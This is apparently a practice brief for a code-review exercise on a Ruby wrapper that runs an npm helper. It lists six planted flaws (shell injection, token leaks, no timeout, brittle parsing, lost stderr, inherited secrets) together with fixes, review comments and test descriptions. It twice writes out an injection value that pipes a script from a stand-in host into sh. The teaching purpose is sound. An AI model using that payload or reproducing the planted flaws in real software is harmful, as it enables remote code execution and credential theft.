# Shell out to the npm helper

Practice brief: [PROBLEM.md](PROBLEM.md) · code: [pr/](pr/)

_Review Room · dependency updates · 15 min · 6 issues_

## Scenario
The npm update checker needs the real package manager, so a Ruby wrapper sends JSON to a Node helper and reads JSON back. The PR gets the happy path right and everything around it wrong: the process boundary is where untrusted repo content, credentials and hung processes meet.

## Issues planted in `pr/`
1. **Shell injection.** The command is one interpolated string, so `Spawner` runs it through `/bin/sh`. A dependency name or registry URL from the repo such as `lodash; curl https://evil.example/x.sh | sh` runs inside the updater container, next to the job's credentials. Pass an argv array (`"node", HELPER_PATH`) so no shell is involved, and move per-call data to stdin, which the protocol already has.
2. **Token on the command line and in the error.** `--auth-token=...` is visible to anything that can list processes and ends up in shell history and crash reports. The failure message embeds the whole command, so the token goes into logs, error trackers and the job's error output. Pass it in the child's environment (or a temp `.npmrc`) and never put the command line in a message.
3. **No timeout.** `spawner.call` gets no `timeout:`, which means wait forever. A helper stuck on a registry call holds the job, and its container, until something outside kills it. Always pass a timeout, kill the child, and raise a typed error.
4. **Parsing assumes clean stdout.** `JSON.parse(stdout)` runs before the status check and on the whole stream. `npm WARN` lines before the JSON make a successful run raise a raw `JSON::ParserError`. On failure, the helper's `error` and `error_class` are thrown away and replaced by `"latest_version failed: <command>"`, so callers can't tell a 404 (dependency removed) from a 401 (bad credentials) from a resolver conflict. Parse the last JSON line, and build `HelperSubprocessFailed` from `error` and `error_class`.
5. **stderr discarded.** `_stderr` is dropped. An out-of-memory crash prints `FATAL ERROR: Reached heap limit` to stderr only, stdout is empty, and the job fails with `JSON::ParserError: unexpected token at ''` (json 2.9.1, the gem bundled with Ruby 3.4), which says nothing. Keep a truncated stderr in the error context.
6. **Whole parent environment passed down.** `ENV.to_h.merge(env)` hands the helper every variable the updater has, including `GITHUB_TOKEN`. The helper runs npm, and npm runs lifecycle scripts and config from the untrusted repo. Start from an allowlist (`PATH`, `HOME`, `LANG`, `TMPDIR`) plus what the call needs, with `unsetenv_others: true`.

## How to test it here
Copy `pr/review_spec.rb.txt` to `pr/review_spec.rb` (or write your own first), then `bundle exec rspec 01-review-room/03-native-helper-subprocess` from `skill_streak_labs/ruby/`. Every example fails on the PR as submitted.
- `never hands a repo-controlled name to a shell`: name `lodash; curl ... | sh` → `FakeSpawner#last.shell` must be `false` and no argv element may contain `curl`.
- `keeps the registry token off the command line and out of error messages`: failing helper → the error message and argv don't contain the token.
- `kills a helper that hangs`: `FakeSpawner.new(hang: true)` raises `FakeSpawner::Hung` when no timeout was passed; expect `HelperSubprocessFailed` and a positive `timeout` on the call.
- `reads the result when the helper prints warnings before the JSON`: stdout `npm WARN ...\n{"result":"4.17.21"}`.
- `surfaces the helper's error class and message`: exit 1 with `{"error":"404 Not Found ...","error_class":"E404"}` → `e.error_class == "E404"`.
- `keeps stderr when the helper dies without JSON`: empty stdout, heap-limit stderr, exit 134 → `HelperSubprocessFailed` with the stderr in `error_context`.
- `does not leak unrelated secrets`: `ENV["GITHUB_TOKEN"]` set in the spec → the child env has no `GITHUB_TOKEN` but does have `PATH`.

## What a good fix looks like
```ruby
child_env = ENV.to_h.slice(*ENV_ALLOWLIST).merge(env)
child_env["NPM_AUTH_TOKEN"] = token if token
stdout, stderr, status = spawner.call(child_env, "node", HELPER_PATH,
                                      stdin_data: JSON.dump(function:, args: args.except(:auth_token)),
                                      timeout: timeout, unsetenv_others: true)
response = last_json_line(stdout)   # {} when there is none
return response.fetch("result") if status.success? && response.key?("result")
raise HelperSubprocessFailed.new(response["error"] || "#{function} exited with status #{status.exitstatus}",
                                 error_class: response["error_class"],
                                 error_context: { function:, exit_status: status.exitstatus, stderr: stderr[0, 50_000] })
# rescue Spawner::Timeout → HelperSubprocessFailed with error_class "Timeout"
```
Then map known `error_class` values to the updater's own error types (registry auth failure, dependency not found, resolution conflict) so the job reports something a customer can act on.

## How dependabot-core does it
Checked in `common/lib/dependabot/shared_helpers.rb` (clone of 2026-11-05), `run_helper_subprocess`:
- escapes the command unless the caller passes `allow_unsafe_shell_command: true`;
- writes `JSON.dump(function:, args:)` to stdin and runs `[env, cmd]` through `CommandHelpers.capture3_with_timeout` with a `timeout:` defaulting to `CommandHelpers::TIMEOUTS::DEFAULT`;
- builds an `error_context` with the function, args, time taken, `stderr_output: stderr[0..50_000]` and the exit value, checks for out-of-memory first, then raises `error_class.new(message:, error_class:, error_context:, trace:)` from the helper's JSON error;
- logs the env only through `sanitize_env_for_logging`, and only when `DEBUG_HELPERS=true`; `DEBUG_FUNCTION=<fn>` prints the bash command to rerun the helper by hand.

## Review comment drafts
- **blocker**: the command is a single interpolated string, so it goes through `/bin/sh`; a dependency name from the repo can run arbitrary commands in the updater. Use an argv array and send data on stdin.
- **blocker**: the registry token is on the command line and inside the error message. Pass it via the child env; never put the command in an error.
- **blocker**: the child gets the full parent environment, `GITHUB_TOKEN` included, while running npm against untrusted repo config. Allowlist the env with `unsetenv_others: true`.
- **major**: no timeout; a hung helper holds the job forever. Pass `timeout:` and map `Spawner::Timeout` to `HelperSubprocessFailed`.
- **major**: `JSON.parse(stdout)` breaks on `npm WARN` lines and discards the helper's `error`/`error_class`. Parse the last JSON line and raise from the payload.
- **minor**: stderr is dropped; keep a truncated copy in `error_context` so OOMs and crashes are diagnosable.

Verdict: block. Minimum before shipping: argv instead of a shell string, secrets out of argv and messages, an allowlisted env, and a timeout. The parsing and stderr fixes can follow in the same PR.

## Interview follow-ups
- Why JSON over stdin/stdout instead of command-line arguments? No quoting problems, no size limits, nothing sensitive in the process list, and the helper is testable on its own with a JSON fixture.
- Why can't the caller just sanitise names? Every ecosystem calls this; one forgotten caller is enough. Fix it at the boundary.
- What else in the repo is untrusted here? `.npmrc` (registry URLs, scripts settings), lifecycle scripts in `package.json`, git URLs. That's why the helper's environment must not hold anything it doesn't need.
- How do you test a process boundary without slow specs? Inject the runner, record argv/env/stdin in a fake, and keep one real smoke test of the runner itself.

## Verification
- 2026-11-05, Ruby 3.4, RSpec 3.13.
- Author specs on the PR as submitted: 5 examples, 0 failures.
- `review_spec.rb.txt` copied to `pr/review_spec.rb`: 7 examples, 7 failures on the PR as submitted; file removed afterwards.
- Fix above applied in `/tmp/skill-streak-ruby/ruby-rr03`: author + review specs, 12 examples, 0 failures.
